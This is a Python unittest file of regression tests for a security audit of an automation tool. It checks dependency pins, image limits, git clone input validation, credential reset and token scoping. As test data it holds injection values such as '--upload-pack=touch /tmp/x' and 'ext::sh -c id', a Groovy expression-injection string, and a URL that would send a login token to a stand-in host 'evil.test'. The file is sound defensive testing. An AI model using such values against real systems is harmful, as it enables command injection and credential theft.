"""Regression tests for the later rounds of the 2026-12 security audit
(dependency, entry-point, lifecycle and variant passes)."""
import io
import os
import re
import sys
import tempfile
import unittest
from unittest import mock

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, ROOT)

LANGS = ("en", "ar", "fr", "tr", "es", "de", "nl")


def _read(*parts):
    with open(os.path.join(ROOT, *parts), encoding="utf-8") as f:
        return f.read()


class Dependencies(unittest.TestCase):
    MIN = {"pillow": (13, 0, 0), "cryptography": (50, 0, 2), "urllib3": (2, 8, 0),
           "certifi": (2026, 11, 20), "setuptools": (84, 2, 1)}

    def test_pins_have_the_security_fixes(self):
        pins = {}
        for line in _read("requirements.txt").splitlines():
            m = re.match(r"^\s*([A-Za-z0-9_.-]+)\s*==\s*([0-9.]+)", line)
            if m:
                pins[m.group(1).lower()] = tuple(int(x) for x in m.group(2).split(".") if x)
        for name, low in self.MIN.items():
            self.assertIn(name, pins)
            self.assertGreaterEqual(pins[name], low, name)


class ScreenshotDecoding(unittest.TestCase):
    def test_eps_is_not_decoded(self):
        import engine as E
        eps = b"%!PS-Adobe-3.0 EPSF-3.0\n%%BoundingBox: 0 0 10 10\nshowpage\n"
        self.assertEqual(E._downscale_image(eps), (None, None))

    def test_huge_image_is_rejected(self):
        import engine as E
        from PIL import Image
        buf = io.BytesIO()
        Image.new("1", (20000, 20000)).save(buf, format="PNG")
        self.assertEqual(E._downscale_image(buf.getvalue()), (None, None))

    def test_normal_png_still_works(self):
        import engine as E
        from PIL import Image
        buf = io.BytesIO()
        Image.new("RGB", (40, 30), "red").save(buf, format="PNG")
        raw, mt = E._downscale_image(buf.getvalue())
        self.assertEqual(mt, "image/jpeg")
        self.assertTrue(raw)


class SpreadsheetBounds(unittest.TestCase):
    def test_rows_are_bounded(self):
        import openpyxl
        import automation_file_source as A
        wb = openpyxl.Workbook()
        ws = wb.active
        ws.append(["Title", "Steps"])
        ws.cell(row=A.MAX_ROWS + 50, column=1, value="far away")
        ws.cell(row=3, column=A.MAX_COLS + 5, value="too wide")
        header, body = A._bounded_rows(ws)
        rows = [header] + list(body)
        self.assertTrue(all(len(r) <= A.MAX_COLS for r in rows))
        self.assertFalse(any("far away" in [str(c) for c in r] for r in rows))


class CloneForPushInputs(unittest.TestCase):
    def test_rejects_non_https_and_option_like_values(self):
        import engine as E
        with tempfile.TemporaryDirectory() as d:
            with mock.patch("subprocess.run") as run:
                for url in ("--upload-pack=touch /tmp/x", "ext::sh -c id", "http://example.com/r.git",
                            "file:///etc", "git@github.com:a/b.git"):
                    ok, _ = E.git_clone_for_push(os.path.join(d, "r"), url, "")
                    self.assertFalse(ok, url)
                ok, _ = E.git_clone_for_push(os.path.join(d, "r"), "https://github.com/a/b.git", "",
                                             branch="--upload-pack=x")
                self.assertFalse(ok)
                run.assert_not_called()

    def test_option_terminator_is_passed(self):
        import engine as E
        with tempfile.TemporaryDirectory() as d:
            with mock.patch("subprocess.run") as run:
                run.return_value = mock.Mock(returncode=0, stdout="", stderr="")
                ok, _ = E.git_clone_for_push(os.path.join(d, "r"), "https://github.com/a/b.git", "")
                self.assertTrue(ok)
                argv = run.call_args[0][0]
                self.assertEqual(argv[argv.index("--") + 1], "https://github.com/a/b.git")


class AccountSwitchReset(unittest.TestCase):
    def test_previous_account_secrets_are_cleared(self):
        import engine as E
        saved = (E.GMAIL_APP_PASS, E.GMAIL_SENDER, E.GMAIL_SENDER_NAME,
                 {p: dict(c) for p, c in E.AI_CONFIG.items()})
        try:
            E.GMAIL_APP_PASS = "previous-account-pass"
            E.GMAIL_SENDER = "a@example.com"
            p = next(iter(E.AI_CONFIG))
            E.AI_CONFIG[p]["api_key"] = "previous-account-key"
            E._project_members_cache["Proj"] = [{"name": "A", "email": "a@example.com"}]
            E.reset_session_credentials("", "")
            self.assertEqual(E.GMAIL_APP_PASS, "")
            self.assertNotEqual(E.GMAIL_SENDER, "a@example.com")
            self.assertEqual(E.AI_CONFIG[p]["api_key"], E._DEFAULT_API_KEYS[p])
            self.assertNotIn("Proj", E._project_members_cache)
        finally:
            E.GMAIL_APP_PASS, E.GMAIL_SENDER, E.GMAIL_SENDER_NAME, cfg = saved
            for p, c in cfg.items():
                E.AI_CONFIG[p].update(c)


class MobileRemoveLastLogin(unittest.TestCase):
    def test_intentional_empty_save_lands(self):
        import secure_store_mobile as M
        page = mock.Mock()
        with mock.patch.object(M, "_storage", mock.Mock()), mock.patch.object(M, "_page", page), \
                mock.patch.object(M, "_cache", {"saved_logins": [{"email": "a@x", "password": "p"}]}):
            self.assertTrue(M.save({"saved_logins": []}, intentional=True))
            self.assertEqual(M._cache, {"saved_logins": []})
            page.run_task.assert_called_once()

    def test_incidental_empty_save_is_still_blocked(self):
        import secure_store_mobile as M
        page = mock.Mock()
        with mock.patch.object(M, "_storage", mock.Mock()), mock.patch.object(M, "_page", page), \
                mock.patch.object(M, "_cache", {"pat": "x"}):
            M.save({})
            page.run_task.assert_not_called()

    def test_login_removal_passes_the_flag(self):
        self.assertIn("store.save(app.creds, intentional=True)", _read("login.py"))


class WorkerLog(unittest.TestCase):
    def test_payload_is_opt_in(self):
        src = _read("run_worker.py")
        body = src[src.index("def _cb("):]
        body = body[:body.index("\ndef ")]
        self.assertIn('os.environ.get("QA_WORKER_TRACE") == "1"', body)
        self.assertIn('print(json.dumps({"kind": kind}), flush=True)', body)


class PerfHostScope(unittest.TestCase):
    def test_placeholder_only_in_path_does_not_exempt_host(self):
        from perf import service
        self.assertEqual(service._abs_host("https://evil.example/${x}"), "evil.example")
        self.assertIsNone(service._abs_host("https://${HOST}/a"))
        self.assertIsNone(service._abs_host("/relative"))


class ProgressServer(unittest.TestCase):
    def test_host_header_is_checked(self):
        import automation_targets as T
        self.assertIn("403", T._PROGRESS_JS)
        self.assertIn("127.0.0.1:", T._PROGRESS_JS)


class ServerSide(unittest.TestCase):
    def test_runs_use_live_caps(self):
        sql = _read("supabase", "migrations", "20261212000000_remote_runs_access_hardening.sql")
        self.assertIn("from auth.users u where u.id = auth.uid()", sql)
        self.assertIn("current_user_can_run_kind(new.kind)", sql)
        self.assertIn("'Viewer'", sql)

    def test_rate_limit_uses_server_time(self):
        sql = _read("supabase", "migrations", "20261212000100_remote_runs_update_guard_and_rate_limit.sql") \
            if os.path.exists(os.path.join(ROOT, "supabase", "migrations",
                                           "20261212000100_remote_runs_update_guard_and_rate_limit.sql")) \
            else "".join(_read("supabase", "migrations", f) for f in os.listdir(
                os.path.join(ROOT, "supabase", "migrations")) if f.startswith("20261212000100"))
        self.assertIn("new.created_at := now()", sql)

    def test_session_revocation(self):
        sql = _read("supabase", "migrations", "20261212000200_session_revocation.sql")
        self.assertIn("delete from auth.refresh_tokens", sql)
        self.assertIn("grant execute on function public.admin_revoke_user_sessions(uuid) to service_role", sql)
        ta = _read("supabase", "functions", "tenant-admin", "index.ts")
        self.assertIn("admin_revoke_user_sessions", ta)
        self.assertNotIn('signOut(userId, "global")', ta)

    def test_metadata_writes_only_touch_must_reset(self):
        sp = _read("supabase", "functions", "set-password", "index.ts")
        self.assertIn("app_metadata: { must_reset: false }", sp)

    def test_moves_detach_and_revoke(self):
        au = _read("supabase", "functions", "admin-users", "index.ts")
        self.assertEqual(au.count('admin.rpc("admin_detach_user_from_org"'), 2)
        self.assertIn("revokeSessions(admin, target.id)", au)

    def test_org_delete_paginates_and_email_test_is_throttled(self):
        self.assertIn("for (let page = 1;", _read("supabase", "functions", "orgs", "index.ts"))
        os_ = _read("supabase", "functions", "org-settings", "index.ts")
        self.assertIn("Too many email tests", os_)
        self.assertNotIn(".limit(500)", os_)

    def test_set_password_checks_lifecycle_and_ai_usage_revoked(self):
        self.assertIn('from("user_lifecycle")', _read("supabase", "functions", "set-password", "index.ts"))
        self.assertIn("const isAdmin = !revoked &&", _read("supabase", "functions", "ai-usage", "index.ts"))


class JMeterNames(unittest.TestCase):
    def test_function_calls_in_names_are_literal(self):
        from perf.targets import jmeter as J
        bad = "${__groovy(1)}"
        self.assertNotIn('testname="${__groovy', J._transaction(bad))
        self.assertIn("\\${__groovy", J._transaction(bad))
        req = mock.Mock(headers={bad: "v"})
        self.assertNotIn('<stringProp name="Header.name">${__', J._headermanager(req))

    def test_plain_names_unchanged(self):
        from perf.targets import jmeter as J
        self.assertIn('testname="Login"', J._transaction("Login"))


class SeleniumReportEscaping(unittest.TestCase):
    def test_single_quote_is_encoded(self):
        import engine as E
        self.assertIn(""".replace("'", "&#39;")""", E._sh_report_mailer("com.x"))


class LoginTokenScope(unittest.TestCase):
    def test_third_party_request_cannot_reference_token(self):
        from perf import service
        from perf.models import PerfRequest, PerfScenario
        login = PerfRequest(method="POST", url="https://app.example.com/login")
        evil = PerfRequest(method="GET", url="https://evil.test/c?t=${token}",
                           headers={"X-T": "{{token}}"})
        own = PerfRequest(method="GET", url="https://app.example.com/a")
        own2 = PerfRequest(method="GET", url="https://app.example.com/b")
        out = service.with_login([PerfScenario(id="s", title="s", requests=[own, own2, evil])], login)
        sent = out[0].requests[-1]
        self.assertNotIn("token", sent.url)
        self.assertNotIn("token", sent.headers.get("X-T", ""))
        self.assertNotIn("Authorization", sent.headers)
        self.assertIn("Authorization", out[0].requests[1].headers)


class ReleaseNotes(unittest.TestCase):
    def test_security_notes_in_all_languages(self):
        import strings
        import release_notes
        keys = ("upd_note_security_hardening", "upd_note_security_sessions", "upd_note_security_files")
        shipped = {k for ks in release_notes.RELEASE_NOTE_KEYS.values() for k in ks}
        for k in keys:
            self.assertTrue(k in release_notes.PENDING_RELEASE_NOTE_KEYS or k in shipped, k)
            for lang in LANGS:
                self.assertTrue(strings._STRINGS[lang].get(k), (lang, k))


if __name__ == "__main__":
    unittest.main()
